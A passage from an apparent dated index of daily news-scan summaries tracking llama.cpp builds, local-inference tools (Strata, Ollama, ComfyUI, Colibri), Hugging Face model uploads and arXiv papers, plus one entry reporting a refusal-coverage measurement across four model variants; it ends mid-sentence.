**2027-01-02 (second scan, 5.6 h) &middot; [Daily news scan (5.6 h): llama.cpp tags b13897 (tag-only) + b13898, b13908, b13909, b13914, b13915 - newest b13915 14:19:30Z 35 assets #36086 jinja printf-style format filter, master == b13915; b13908 carries #36394 CUDA fused radix TOP_K (tested on RTX 5060 sm_120), b13914 #36538 enables prism.hadamard for gemma4 + inkling2_loop, b13909 #35455 ggml-alloc, b13898 #35454 CUDA I64 cpy; 24 items incl. #36573/#36579 IQ1_M + IQ1_S few-row MMQ PRs (DSV4.1 1-bit shape), #36576 Qwen MTP catch-up skip + draft-graph reuse, #36589/#36594 --act-type bf16 aborts at load with -np>1 --no-kv-unified, #36587 Vulkan radix TOP_K order nondeterministic, #36597 EOG-in-thinking -> empty content + finish_reason stop; unslothai fork #1226 Qwen4 gate activations in F16 (KLD -3.2..-14.9%) and #1225 AVX2/AVX-512 RAM-expert kernels (Q4_K prompt up to 3x/core, bit-identical, LLAMA_MOE_CPU_MISS=1) - fork-only; Strata v0.2.49 unchanged (feed 175, 0 commits), 89 items: #13420 Qwen4-35B-A3B long-context 0.1.97/0.99 peak vs 0.1.100 collapse vs 0.101 -14% (RTX 3070 mobile 8 GB), PR #13397 Windows near-full-card WDDM in-place tiled repack (+67% decode, shared mem 3,253->2,869 MiB), PR #13406 ncx counts page-file growth before cutting pinned RAM (--ram-gib 10: 0->10 GiB), #13410 hy4 temp-0 not self-consistent and DFly2 changes it, #13394 0 expert slots, #13425 SWA wrap OOB, #13399 Arc A770 logits NaN, #13388 502 on max_tokens; Ollama/ComfyUI/Colibri unchanged with 0/0/0 commits (Ollama #21255/#21256 LagunaParser `<tool_call>` flush, #21259 retry cap 2; ComfyUI #18817 PyAV 19.2.0 breaks MP3, #18816 FastTokenizer; Colibri #3727/#3726); HF 997 repos created in window (1000-cap = exact window) - Ajax-9B pewdiepie finetune of Qwen 3.5 9B (GAIA 26.2 stock harness / 39.7 same model in Odysseus harness / 54.7 after training, BrowseComp 8/13/31), karwin ATXQ-Win12G 23.1 GB, TernaryNet Glimmer ternary, vaultpls Looped Glimmer, AtomicChat card-only -1,701 B; YouTube 2 in-window: RepoChad names Modulator/PathGuide (Apache-2.0) = the method behind HN 51141956 - 28 jobs x3: DeepSeek V4.1 Flash 77->~98%, Qwen4 38->56%, Qwen4 empty replies 16/84->0, review 8/20->19/20, 1.5-3x tool calls, mutation checks and fresh-session review; arXiv did not advance; HN nbHits 204 (Ajax 129p, Hy4.1 4x on RX 7900 XT, ProjectDiscovery post-mortem, Nemotron 3.5 Decision as a re-surface of a 12-15 blog); Reddit blocked; Google Photos Pull 10 = 0 new captures, 304/304 triaged, 0 untriaged; D: 27.9 GiB free](NEWS-2027-01-02b.md)**

**2027-01-02 &middot; [Daily news scan (18.6 h): llama.cpp tags b13885-b13895 (newest b13895 01-01T21:49:14Z 35 assets #36520 chat add_generation_prompt; b13886 carries #36297 CUDA MMQ for Q4_K/Q5_K MoE experts on RTX 30/40/50; b13894 #36172 MXFP4 aligned loads; b13887 #36253; b13888/b13893 jinja; master 87ef6595c4 14 ahead with #36394 radix TOP_K, #35455 ggml-alloc); 62 items including #36567 SoloKV/DELOS shared KV (Qwen4/Qwen3.8-Flash-Next 256K 5.1-6.2 GiB -> 313 MiB), #36504/#36561 --moe-cache-fit misses MUL_MAT_ID scratch -> OOM at 30K prompt, #36555/#36556 cross-slot CPU-MoE logprobs, #36536 AVX2 Q8_0 -128 overflow, #36570 dio ZFS; Strata ships v0.2.49 (19:27:33Z, 75 assets, Control + glimmer/inkling/nemochonk/q4-lite 0.1.101, feed 175; Qwen3.8-Flash-Next Windows CUDA engine still 0.1.97 -> #12357 open -> no bump; RTX 5070 vendor row vision 9.10 -> 3.23 s) with 0.1.101 fixes contested (#13293 8 GB laptop -26%, #13304/#13336 NemoChonk, #13316 RDNA4 cliff, #13056 q4 tier reset -27%) and Agnes 3.1 Flash found to be qwen4exp-48-layer (PR #12908); Ollama v0.40.26 unchanged (b13895 bump, #21226 JSON int args); ComfyUI v0.50.0 unchanged (#18809 cu135/python 3.14 portable, #18812 FP16 attention overflow); Colibri v2.5.0 unchanged (#3725 Hy4.1/DFly2.1); ik_llama #3470 Dory 2.0 PR; HF moves Neutrino-2 d266059021d3/018760ad692f, Xing4.1-Flash, LastKV-Qwen4, AtomicChat card-only; arXiv did not advance; Google Photos Pull 9 = 2 captures, both skipped, 304/304 triaged](NEWS-2027-01-02.md)**

**2027-01-01 &middot; [Daily news scan (24.0 h): llama.cpp publishes v1.3.0 (12-31T14:33:09Z, 1 asset nightly-tag.txt, tree e805ea6e42, first rolling tag b13868) plus tags b13865-b13884 (newest b13884 14:40:56Z 8 assets #35720 Vulkan rms_norm; newest 35-asset b13883 = #36411 Vulkan split-k carrying #31156 graph arenas with LLAMA_GRAPH_ARENAS_DISABLE=1; #36369 CUDA Q8_1 tile scales in FP32 b13882, non-MMA GPUs only; #36345 DFly2 quantized KV+mmproj b13866; #34984 Vulkan MoE cache b13870); 75 items with #36503 BF16 ple_conv1d loses direct depthwise conv on CUDA (ISTA GSQ-RCO), #36476 JSON-schema grammar truncates numbers (+PR #36477), #36481 LLGuidance silent disable, #36447/#36442 server param overrides, #36491 first-char tool-arg strip at 100k ctx; Strata no release (v0.2.48 unchanged, feed 174, 0 commits) with 243 items: PR #12849 Flash-Next short-prefix checkpoint, Qwen4 0.1.100 regression cluster (#13023 prefill 10.7x slower at 108K, #12835 disk reads in resident mode, #12833/#12982/#13009 decode drops, #12838 wrong expert weights, #12844 Windows picture cache, #12866 GSQ-RCO-Q4_K_S 404), #12357 open; NEW Agnes-AI/Agnes-3.1-Flash and Agnes-3.1-Pro (12-31T09:49Z) + 01-01 derivative wave, Xing4.1-Flash 285B; Ollama v0.40.26 unchanged (#21164 phrase loops, #21186 global KV type, #21182 ps placement); ComfyUI v0.50.0 unchanged (#18795 ModelPatcher 2x memory); arXiv Fri 1 Jan advances (cs.CL 74 new, cs.LG 150) with 2612.49167 SWA inference-engine defect study; Google Photos Pull 8 = 1 capture, 302/302 triaged](NEWS-2027-01-01.md)**

**2026-12-31 &middot; [Daily news scan (24.0 h): llama.cpp ships b13833-b13863 (25 tags; newest b13863 14:00:52Z 35 assets = ggml 1.4.0 sync; tag-only b13865 carries the v1.3.0 bump #36418 with no v1.3.0 release; #36267 misaligned views fixed in b13837, #35929 DFly2 HY4, #35853 Anthropic streaming blocks, #36325 CUDA FA F16 overflow; after the tag #36345 DFly2 with quantized KV + mmproj; open #36351 checkpoint erasure + PRs #36375/#36415, #36342 MoE-cache timing side channel, #36379 quantize_q8_0 imatrix ignored, #36378 -ctki, #36376 midnight template); Strata ships v0.2.47 and v0.2.48 (Control 0.1.100, q4-lite/nemochonk/hy4 0.1.100, Flash-Next Windows CUDA engine still 0.1.97; feed 174) while #12357 keeps the bump blocked and a Qwen4 v3.5 hc_attn_up.weight load failure wave (#12720/#12743/#12747/#12725) plus #12767/#12765/#12731 land; ComfyUI merges Qwen-Image 3.5 (#18770); Colibri PR #3689 opens Muse Glimmer 1.5 30B; arXiv Thu 31 Dec advances (cs.CL 81 new, cs.LG 121) with Dory2.0 4B (2612.47240), GGUFlash (2612.48743), InvariKV (2612.48839), SignoffBench (2612.47438); HF AtomicChat card-only move; Google Photos Pull 7 = 1 capture, 301/301 triaged](NEWS-2026-12-31.md)**
**2026-12-30 &middot; [Daily news scan (24.0 h): llama.cpp tags b13802-b13816 (12 tags; newest **b13816** = 2-asset cudart-only, 36-asset **b13815** carries Vulkan 2-row K-quant MMVQ; #36163 CUDA small-K MMVQ, #36206 jinja loop.changed, #33411 HIP wmma/mmq-few, #35700 disk cache files 0600, #36115 mtmd depthwise conv, #33537 dflash reserve fix; new PR #36283 q2_0 subnormal scales, PR #36297 CUDA Q4_K MoE MMQ, #36292/#36310 CPU GELU fp16 table, #36309 mid-prompt checkpoints, #36311 ROCm gfx1201 VRAM regression, #36149 iGPU MoE cache untagged; #36112 closed); Strata ships v0.2.46 (Control 0.1.98, engines 0.1.98 Linux-AMD only - NVIDIA CUDA carries 0.1.97; feed 172; #12233/#12236 closed) and tags v0.2.47 (release 404, 0.1.99 RC) while #12357 reports Flash-Next 0.1.97 sm_120 decode -23..-33% / prefill -23..-39%; Ollama v0.40.26 unchanged with 0.40.26 regressions #21117 CUDA OOM and #21108 DFlash spill; ComfyUI v0.50.0 unchanged with #18751 Z-Image hires OOM, #18758 fp8_linear mutation, #18739 OpenPixelMark watermark; Colibri v2.5.0 unchanged (#3679/#3678 Metal chunk leak, #3674 F-Secure flag); Xylolabs Qwen4 GSQ-RCO moves to 2b358cf30fb1 adding an imatrix (389 MB), 3,992 new HF repos (MiniCPM-o 5.5, Muse-Glimmer, MiniCPM5-15B-A2.5B waves); arXiv Wed 30 Dec advances (cs.CL 65 new, cs.LG 119) with 2612.45641 single-run testing 52-73% wrong; Qwen-Image-3.5 released on HN](NEWS-2026-12-30.md)**

**2026-12-29 &middot; [Daily news scan (24.0 h): llama.cpp tags b13755-b13801 (18 tags, 16 releases - b13761/b13782 tag-only; newest b13801 = master; #33248 disk-backed host MoE cache b13758, #36012 RoPE K-shift fix b13789 lifting the #35930 VOID, #34469 --swa-full keep-all b13791 with #36076 closed citing it, #36141 jinja join b13797; new #36187/#36188 Windows shared-GPU prompt-cache OOM, #36199 SWA unified KV multi-ubatch, #36124 K-quant underflow + PR #36127); Strata ships v0.2.45 (engines + Control 0.1.97, 98 assets, feed 171, Hy4.1-Flash rewrite, RTX 5070 12 GB Compact+MTP +1-3% PP/+5% 128K gen) with #12233 Unsloth Qwen4 v3.5 not recognized, #12221 Flash-Next `</parameter>` tool-arg truncation, #12248 q4_lite 0.1.97 RX 6800 XT -26-29%, #12253 Linux HIP segfaults, determinism cluster #12205-12201; Ollama v0.40.26 unchanged (#21038 auto MoE cache PR, #21046 qwen4 parser, #21027 machine-code CUDA); ComfyUI v0.50.0 unchanged (#18735 EasyCache malloc_graph, #18736 spark-attn-adaptive); Colibri ships v2.5.0 (95 assets, desktop installers, NemoChonk/Hy4-Flash/Ergo); Unsloth Qwen4 README move e1bd2361e113, Xylolabs adds IQ3_M/IQ4_XS; arXiv Tue 29 Dec advanced (cs.CL 142 new / cs.LG 288 new; DSpine2 2612.42290, Solo or Spawn 2612.41716); YouTube 5 in-window (Junk GPU Lab P100 404 engine, Luke NemoChonk Nano, RepoChad uncensored Dory 2.0, QEngine+Glimmer, Tech With Tim); Google Photos newest Dec 28 4:04:32 PM, 218-229 triaged (7 kept, 5 skipped), 63 untriaged](NEWS-2026-12-29.md)**

**2026-12-28 &middot; [Daily news scan (24.0 h): llama.cpp tags b13733-b13755 (b13755 tag-only, b13746/b13750 absent, newest release b13754; #33975 BF16 activations now TAGGED at b13733, #32458 sampling fast path at b13735, #35898 prompt-cache save at b13744, #36083 scheduler after vision at b13745, #35361 Inkling BF16 fusions at b13743; K-quant encoder fp16 d underflow #36124 + fix PR #36127; --swa-full + RAM prompt cache changes output #36076 and -np>1 prefix deadlock #36108); Unsloth Qwen4-35B-A3B "Dynamic v3.5" repack moves repo to 61e125a455 (UD-IQ2_XXS shard1 +520 MB, UD-Q4_K_XL +377 MB); Strata no release (v0.2.44/0.1.94 unchanged, feed 170) with 172 items led by Windows Qwen3.8-Flash-Next 0.1.94 auto KV-spill pin 3.09 GiB before arena check -> prefill 841 -> 55-68 tok/s, decode 43.6 -> 4.8-12 (#12118), 0.1.94/0.1.96 decode regressions (#12080 -41%, #12130 32.7 -> 22-24), dsv41 unpinned slot-reuse wrong experts (#12123), IQ4_XS multi-column bitwise change since 0.2.37 (#12095); Ollama v0.40.26 unchanged with Muse-Glimmer midnight date-line cache invalidation (#20982) and empty-parameter tool 400 (#20993 PR); ComfyUI v0.50.0 with RAMPressureCache over-eviction PR #18707; Colibri v2.5.0 reaches main (tag only, release 404); YouTube looped Qwen4, DFlash2 explainer](NEWS-2026-12-28.md)**

**2026-12-27 &middot; [Daily news scan (24.0 h): llama.cpp tags b13722-b13732 (b13732 tag-only, newest release b13731; #35961 --moe-cache-fit fix in b13725, #35989 multi-seq Qwen4 prefill in b13731, #36014 skinny CUDA matmul in b13732, #33975 opt-in BF16 activations and #32458 sampling fast path untagged on master; #35930 KV-shift fix PR #36012 still open; DFlash2 long-prompt CUDA IMA #36051); Strata ships no release (v0.2.44/0.1.94 unchanged, feed 170) with --vram-reserve-mib exceeded by 6.3 GiB (#11935/#11959 Draft), q4_lite 0.1.94 12 GB RTX 5070 80-114 -> 20-26 tok/s (#11906) vs 16 GB retest no regression (#11784) and 24 GB -7..-11% (#11886), DFlash2 deferred-span crash (#11933); Ollama v0.40.26 unchanged with stale freed-VRAM fix #20966 open and glm-ocr regression #20938; ComfyUI v0.50.0 unchanged with high-RAM Windows LTX-Video regression (#18695); Colibri dev gateway security cluster #3614-3617; HF Hy4.1 official mmproj, Neutrino-2 Vulkan/CPU card; arXiv frozen and HN Epoch lag + HOpt harness cache audit](NEWS-2026-12-27.md)**
**2026-12-26 &middot; [Daily news scan (24.0 h): llama.cpp tags b13711-b13721 (b13721 = master, 11 merges all SYCL/OpenCL/Vulkan/gemma4; b13716 0-asset release, four tag-only) with AVX-VNNI-gated AVX2 Q4_K repack (#35890), --moe-cache-fit fix (#35961), prompt-cache save (#35898) and KV-shift attn_factor bug (#35930) all open; Strata ships v0.2.43 (hy4 0.1.95, RTX 5070 12 GB row) and v0.2.44 (nemochonk 0.1.96, RTX 5070 chat +5.4%, feed seq 170) while the main Qwen/Inkling engine stays 0.1.94 and a Windows sm_120 0.1.94 silent exit opens (#11726); Ollama merges the ollama ps undercount fix (#20886, post-v0.40.26) and opens the Inkling stop-list fix (#20922); a second Neutrino-2 GGUF port appears (shurenberg23, packed 5.23 GB); arXiv frozen](NEWS-2026-12-26.md)**


**2026-12-25 &middot; [Daily news scan (24.0 h): llama.cpp ships 20 releases b13691-b13710 plus tag-only b13690 (WebGPU split GLU #35727), with startup mmap prefetch skipped for host-resident MoE experts (#35518, b13698, load 3,611 -> 1,184 ms), CPU soft_max fused (#26468, b13695) and Muse parser union-typed tool args (#35590, b13691); Strata ships v0.2.42 (Control and engines 0.1.94, 85 assets, all five official NemoChonk GSQ-RCO GGUFs, random default seed) while Flash-Next prefill/decode regressions (#11566, #11275) and Qwen4 packing/prefix-cache issues (#11588, #11593) stay open; Ollama promotes v0.40.26 to stable (b13665) and opens an `ollama ps` undercount fix (#20886) and Inkling empty-reply stop-list bug (#20908); first Neutrino-2 GGUF ports (Q5_0 18.65 GB on stock llama.cpp b13638); arXiv 25 Dec adds 79 cs.CL / 97 cs.LG new (looped-LM KV reuse 2612.41143, RSIBench self-improving Pi harness 2612.41450, judge-bias audit 2612.41429); Reddit blocked; Google Photos newest Dec 21](NEWS-2026-12-25.md)**
**2026-12-24 &middot; [Daily news scan (24.0 h): llama.cpp ships 25 releases b13661-b13689 plus tag-only b13670, merging CUDA MoE shared-expert overlap (#35512, b13667), GLU in-place compute-buffer cut (#34944, b13668) and DFlash target gather on target device (#35642, b13681); Strata ships v0.2.41 (engine/Control 0.1.93, q4_lite 0.1.93 everywhere) with Flash-Next and Qwen4 decode regressions (#11275/#11311/#11414); Ollama v0.40.26-rc1 (b13665); ComfyUI v0.50.0 published; FermionResearch Neutrino-2 4.80 GB Inkling-2-Mini derivative](NEWS-2026-12-24.md)**

**2026-12-23 &middot; [Daily news scan (24.0 h): llama.cpp ships 27 releases b13605-b13660 plus tag-only b13661, merging CUDA group MMVQ (#34307, b13633), Inkling OUT_PROD depth mix (#35255, b13638), Vulkan FP8 KV FA (#35377, b13636), sm_120 batched-GEMM alignment fixes (#35567/#35572, b13647/b13648) and imatrix guard (#35666, b13654); Blackwell sm_120 CUDA 13.5 FA crash at head_dim=256 ctx=57344 (#35599) and CUDA FA long-context recall loss at large ubatch (#35562); Strata ships 0.2.39 (engines 0.1.91, native DeepSeek-V4.1-Flash-1214) and 0.2.40 (Control 0.1.92 hotfix), with hybrid P+E L3_PF static slices (#11117), pcie share cost on Qwen3.8-Flash-Next (#11131) and fresh-install q4_lite SHA mismatch (#11170); Ollama merges native agent runtime (#20443); ComfyUI tags v0.50.0 (release 404) with Muse-Glimmer native support (#18589); NVIDIA publishes Dory2.0-4B looped GDP model (nvidia GGUF 12-22, no llama.cpp/Strata support yet); arXiv Wed 23 Dec adds 72 cs.CL / 129 cs.LG new (Measure First 2612.36359, 2DSD 2612.35772, BridgeChain 2612.36074, Nested-MoE 2612.37744); D: 31 GiB free](NEWS-2026-12-23.md)**

**2026-12-22 &middot; [Daily news scan (24.0 h): llama.cpp publishes b13574-b13604 (22 releases) with `--kv-offload-dir` for sparse-attention K/V (#34174, b13580), `--cpu-moe` imatrix split-copy fix (#34482, b13586), CUDA ssm_conv_state tiling (#34386, b13602), 19 commits untagged (#35189, #34787, #35486, #35463, #35492); Strata ships 0.2.37 (Qwen4 engine 0.1.89, vendor RTX 5070 12 GB WDDM CLI prefill 6.41x) and 0.2.38 (Muse-Glimmer 0.1.90) with reserve/cache/MTP/freeze regressions breaking out (#10833, #10810, #10821, #10851, #10853, #10781); arXiv Tue 22 Dec adds 146 cs.CL / 322 cs.LG new (LoopLattice 2612.33353, MoE verify expert-activation footprint 2612.32635); D: falls to 31 GiB free](NEWS-2026-12-22.md)**

**2026-12-21 &middot; [Daily news scan (24.0 h): llama.cpp b13549-b13572 with MoE-cache warmup on by default (#35301), IQ2_S->q8_0 on load (#35307), the --moe-cache-fit+mmproj fix (#35356) and older-driver crash fix (#35378); Strata 0.2.36 / 0.2.36.1 ships NemoChonk 0.1.88 hotfix while Qwen4 stays 0.1.84; Nemotron-Labs Cascade-3-30B-A3B draws 32 HF derivatives; OpenAI publishes an EIM1 goal-drift incident report; arXiv 2612.29580 bf16 recurrent-state rounding stalls hybrid reasoning and 2612.29776 tests action gates](NEWS-2026-12-21.md)**

**2026-12-20 (b) &middot; [Second news scan (3.2 h delta): llama.cpp b13542-b13548 release objects, b13548 == master, CUDA rms_norm_f32 launch bounds (#34667) and on-load IQ2_XS->q8_0 MMQ re-quant (#35243); PRs #35307 IQ2_S, #35301 MoE-cache warmup, #35306 host-RAM Tier-2 cache, #35302 Glimmer reasoning budget (+tools crash); Strata 0.2.35 holds with 32 new ncx items (top_k sort 17.5-19.2 ms, 4096 prefill clamp, Q4_0 DFlash-2 selector -4.2 pp, 3090+3060 = 3 t/s); Xylolabs NemoChonk-Flash 422B KLD table; Colibri PR #3504 for NemoChonk Nano; HN Prune multi-agent ablation cuts 46-84% cost; YouTube NemoChonk 3-engine comparison and Glimmer drafter-off warning; Google Photos unreachable; D: 31.7 GiB free](NEWS-2026-12-20b.md)**

**2026-12-20 &middot; [Daily news scan (20.8 h): llama.cpp publishes 26 releases b13516-b13541 plus tag-only b13542 with CUDA q2_k/Q3_K on-load upcasts, Inkling indexed-bias Q grouping (#33995) and the exact-GELU fix (#35117); Ollama promotes v0.40.25 to stable by rename; Strata 0.2.35 holds while 128 NemoChonk issues land (sampling bug PR #10407, 12/16 GB planner failures, Muse Glimmer PR stack); ggml-org publishes a Nemotron Decision 8B GGUF (Q4_K_M 5.77 GB); Muse Glimmer's chat template writes the date at the top of every prompt; D: free fell to 32.7 GiB](NEWS-2026-12-20.md)**

**2026-12-19 (b) &middot; [Second news scan (2.1 h delta): Strata ships 0.2.35 with a native NemoChonk 95B-A7B engine (strata-nemochonk 0.1.85, Control 0.1.85, app 0.2.35, NVIDIA Qwen4 engine stays 0.1.84) and feed seq 160; llama.cpp tags b13508-b13515 releases plus b13516 tag-only (#34276 in b13515, #26460 in b13516, #35218 on master), #35226 DFlash draft-device fix and #35154 Glimmer SWA KV PRs open; Unsloth Muse Glimmer 1.5 GGUFs (UD-Q4_K_XL 15.69 GB, UD-IQ2_XXS 10.74 GB) and the NemoChonk Strata pack land; Ollama rc0 unchanged with #20689/#20685/#20686; ComfyUI v0.49.3 tag-only with #18584/#18583; arXiv frozen; YouTube 7 in-window caps; HN TinkerBench/Vals IBM Bob/CommunityKV/Next Olmo/JetBrains Junie](NEWS-2026-12-19b.md)**

**2026-12-19 &middot; [Daily news scan: llama.cpp tags 19 builds to b13507/b13508, tagging #34863/#31512 in b13487 and #34768 in b13502 with #34276/#26460 untagged; Meta ships Muse Glimmer 1.5 30B dense; Mistral 5 Nano / NemoChonk 95B-A7B gets Unsloth GGUFs and chonk.cpp v1.2.0; Ollama v0.40.25-rc0 bumps to b13494; Strata 0.2.34 files 97 items including a 37% --deterministic decode cost and a boolean tool-arg reuse break; Capy Swarms, Paradigm relays and Agensh/Epoch swarm studies surface](NEWS-2026-12-19.md)**

**2026-12-18 &middot; [Daily news scan: llama.cpp tags b13435-b13465 with `--moe-cache-fit` in b13435 and #34863/#31512 untagged on master; Strata ships 0.2.34 / Control+engines 0.1.84 retiring strata-q4-lite on AMD and adding opt-in STRATA_REPEATABLE; Ollama v0.40.24 bumps to b13448; ComfyUI v0.49.2 is tag-only with a silent img2img denoise report; nvidia Qwen4-NVFP4 moves revision; HF SmolSwarm 9B trains a 4-agent shared-board team](NEWS-2026-12-18.md)**

**2026-12-17 &middot; [Daily news scan: llama.cpp tags b13406-b13418 and merges `--moe-cache-fit` (#34318) untagged; #34957 fixes a 35 % qwen3.6-MoE E-core slowdown in b13410, #34973 changes host-lookup MoE-cache numerics in b13412, #32159 is tagged from b13406; Ollama promotes v0.40.23 to stable by rename; Strata files 87 items with a Windows 0.1.79/0.1.83 crash and slowdown reports; NVIDIA publishes a 46.9 GB NVFP4 Qwen4-35B-A3B](NEWS-2026-12-17.md)**
Window **2026-12-16T21:20Z -> 2026-12-17T14:30Z (~17.2 h)** on **36.49 GiB free physical** and **23.91 GiB commit**,
card 1 %, Ollama pid 58384, WSL Stopped. **llama.cpp: newest tag `b13418`** (tree 10:32:46Z, published 14:19:32Z,
`#31751`; `v1.2.0` unchanged), 12 tags in window, `master` 17 commits ahead (`385bfa385`). **`#32159` is tagged from
`b13406`**; **VOID band `b13406..b13409`** for qwen3.6-MoE + Vulkan on E-core Intel (`#34579` thread sync; fixed by
`#34957` in **`b13410`**); **`#34973` in `b13412`** restores host-lookup MoE-cache Gate/Up/Swiglu fusion and changes
numerics; **untagged `#34318` `--moe-cache-fit`** (auto cache args; on RTX 5090 + Core Ultra 9 285K auto is 91-99 %
of manual at 12-16 GiB, 77-82 % at 8 GiB), `#34964` (unified KV k-pool reserve 4x), `#29144` (LoRA expert-count OOB),
`#34980`, `#34995`; open PRs `#35010` (`--fit` over-counts Qwen4 lazy table by 10.7 GiB), `#34963` (zero padded K/V
rows in FA), `#35007` (prefetch +23 % prompt M4). **Ollama: `v0.40.23` promoted to STABLE by rename** (`created_at`
12-16T20:31Z > `published_at` 12-14T20:48Z; b13269; Nemotron 3.5 Decision 8B 7.2 GB, Clef 2 35 GB Apple-only,
d3.1-nano; PR `#20602` would bump to b13396), `#20601` 12 GB+32 GB Qwen4 GPF, `#19767` still re-reads from token 0
on b13269, `#20619`/`#20621` Pascal sm_61. **Strata: `v0.2.33` unchanged, 0 commits, 87 items created** -
`#10046` RTX 4090 Windows 0.1.79/0.1.83 `0xc0000005` crash at first generation (11 WER; 0.1.77 clean), `#10068` RTX
5080 7-24 % slower, `#10080` RX 7900 XT main engine 158.3 -> 46.4 t/s, `#10066` Q4S Windows working set 17.27 GiB,
`#10084` conversation-cache budget counts `--ple-gguf` PLE (62.7 GiB OOM kill), `#10041` single-slot evicts cached
conversation, `#10094` 3080 Ti 12 GB external row (156.7 chat / 214.8 code MTP / 1,797 prefill). **ComfyUI: v0.49.0
newest, v0.49.1/.2 404**; open `#18531` Qwen4 TextGenerateV2 12 GB GPU slab cache (3060 12 GB decode 12.8 -> 59.5
t/s, 128/128 exact), `#18546` native MTP/DFlash2/suffix spec decode, `#18538` `/free`+gc (RAM 42 -> 17.5 GB),
`#18540` Qwen-Image 2.1 RDNA3 Conv3d segfault. **Colibri: v2.4.0, 0 commits.** **HF: `nvidia/Qwen4-35B-A3B-NVFP4`
46.88 GB (vLLM/SGLang Blackwell, BF16 KV, no MTP)**, Xylolabs GSQ-RCO Qwen4 with KLD table (IQ3_S 0.1462 vs ISTA
0.1236; IQ2_S 0.2510 vs 0.2618), `eaddario/Inkling-2-Mini-DKL` (Q3_K 11.42 GB KLD 0.042, Q4_K 14.68 GB 0.0136;
Q2_K broken), `perplexity-ai/hydra-1-flash` (321B MoE, not fit), `omko-ai` Inkling +32 B per quant. **arXiv
advanced to Thu 17 Dec**: cs.CL 54/57/55 (166), cs.LG 124/133/137 (394); read AutoRAN 2612.26803, DualPath
2612.26669, Calibration Forward 2612.26804, CaRE 2612.26958, Critical MoE Experts 2612.27085, QuantLB 2612.25099,
Truth mu 2612.25460. **YT**: 7 in-window uploads captioned (RepoChad NVFP4 Qwen4 and V4.1-Flash ladder, Tensor
Garage Ollama 88 builds behind b13357, Unbiased Bob V4.1-Flash API-vs-local, Locally cost catalog, Matthew Berman
1214, Cosmo-Edge Ideogram 4.6 ComfyUI 387 renders). **RD**: 100 posts (~15.2 h) - `1yml20b` 5090 Qwen4 four-way
(Base Q8 49/49, UD-Q4_K_XL 47/49, Swift, ThinkingCap), `1yms6u0` NVFP4 agent seams, removed MI25/Caldera/omlx
threads. **HN**: 782 stories, 13 on-axis, none measured ("Running Qwen2.5 3B at 200 tokens/sec on an RTX 5070"
unread). Shortlist: edit llama.cpp gate to `b13418` + bands/untagged; **gated download at `b13418`, or wait for the
first tag after 13:39Z 12-17 carrying `#34318` (`--moe-cache-fit`) + `#34964`**; edit Strata/Ollama/ComfyUI
declarations; local no-download MTP placement pair behind them. Gates at end: **36.48 GiB free**, commit free
**23.74 GiB**, GPU 2,366 MiB at 11 %, WSL Stopped.

**2026-11-16 &middot; [Coverage probe v3: the refusal axis saturates at 30/30, and the instrument found two errors of its own](COVERAGE-2026-11-16.md)**

A measured result rather than a scan: the Track B instrument's thirty-item set, run on four arms. Coverage
**29/30 (base), 30/30 (abliterated), 30/30 (`gpt-oss`), 30/30 (coder)** - ten new `bs17`-mould items were
answered by every arm, so the base/abliterated gap is still one item on a bigger denominator, and **120
opportunities produced zero lawful refusals**, including from the two arms that write ransomware. The
discrimination is in **specificity**: `gpt-oss` cited a "Restatement SS 2.2" that does not exist, the base
model signed the load-line **rise** where the other three got the droop, and the coder's 10/10 comes from
terseness rather than correctness. Two instrument errors are disclosed in the file - a 200-token cap that
truncated **10 of 10** items on every arm, and a rubric that encoded the **3200 MT/s** unit interval where
the answer is the **6400 MT/s** one, moving all four arms in the same direction. Classifier unchanged,
**10/10 agreement** again. Recommendation: make coverage **facts delivered / facts demanded**.

**2026-12-16 (b) &middot; [Second news scan: llama.cpp tags b13377/b13378/b13382/b13385 in six hours - b13385 is newest with the Qwen4 DFlash2 tap fix and per-device MoE-cache binding, a qwen4exp multi-slot "////" collapse is filed, and the CUDA MUL_MAT_ID one-column over-store fix is untagged; Ollama renames its rc to rc3 and adds an Inkling-2-mini CUDA KV OOM; Strata files 30 items including an 0.1.83 Xid 31 prefill crash and a Windows update WinError 5; ComfyUI tag v0.49.2 is a 404 release](NEWS-2026-12-16b.md)**
A second same-day run (window 2026-12-16T15:00Z -> 21:20Z, ~6.3 h) on **32.79 GiB free physical** and **20.81 GiB
commit**, card **2 %**, Ollama pid 58384, WSL Stopped. **llama.cpp: newest tag `b13385`** (published 18:50:05Z,
tree `451ada150` 16:56:37Z; `v1.2.0` unchanged) - `b13377`/`b13378`/`b13382` (first with **`#33695`** Qwen4
DFlash2 `attn_mix` tap fix: PRO 6000 code 210 -> 434 t/s, acceptance 29 -> 51 %; Qwen3.8-Flash-Next drafters are
`hc_mean` and get no default) and `b13385` (**`#34911`** per-device MoE-cache binding for `inkling2_loop` layer
split; `#34879`); **`master` 15 commits ahead** to `e14727229` (20:46Z), including **`#32159`** (20:39Z, untagged)
CUDA one-column `MUL_MAT_ID` store past expert rows (one token + odd expert row count writes the next slot).
New VOID rules: **`#34920`** qwen4exp collapses to `////` under `-np 4 -kvu` on >512-token prompts on
`8d406b0`/12-14 (from `b13267`; fresh server passed all stress arms; long-uptime poisoned state) - our
`--parallel 1` rows unaffected, multi-slot rows VOID; **`#34943`** `#34202` shared compute buffers ~50 % slower
with MTP + `--split-mode tensor` on 2x sm_120 (dense too; `LLAMA_SHARE_COMPUTE_BUFFERS=0` restores). **Strata:**
no release/commit (v0.2.33, `main` 08:09Z); 30 items - **`#9993`** 0.1.83 Xid 31 at ~13K prefill on
GSQ-RCO-Q4_K_S (two-GPU peer split; PLE upload / `copy_i32`; Q4_K_XL fine; related `#8307` is Flash-Next),
**`#10004`** Windows 0.1.83 update WinError 5 on `updtest.json` rename, **`#10011`/`#9984`** AMD q4-lite 0.1.83
decode -30 % (lend slots 419 -> 0), **`#9857`** tool-call written form/arg order breaks slot reuse (cached_tokens
0 -> 2166/2179; 3/24,5/24 -> 0/24), `#8919` AUTO NO-BORROW opt-in. **Ollama:** `v0.40.23-rc3` (fourth name,
`b13269` body unchanged); merges `#20569`, `#20571`, `#18873`, `#20439`, `#20593`, `#20537`; new `#20582`
Inkling-2-mini CUDA KV OOM on 8 GB VRAM + 32 GB RAM Windows and PR `#20583`. **ComfyUI:** tag `v0.49.2` with 404
release (`#18521` closed unmerged); `#18527` merged cuDNN attention priority for SM90/SM10X Windows; `#18517`
Krea2 SIGABRT fixed by `--disable-comfy-compiler`; `#18518` ROCm 7.14 DynamicVRAM silent corruption; `#18512` PR
Gemma 4 12B FP8 Windows 12 GB 1.92 -> 5.61 t/s with `--disable-pinned-memory`. **HF:** `AtomicChat` moved
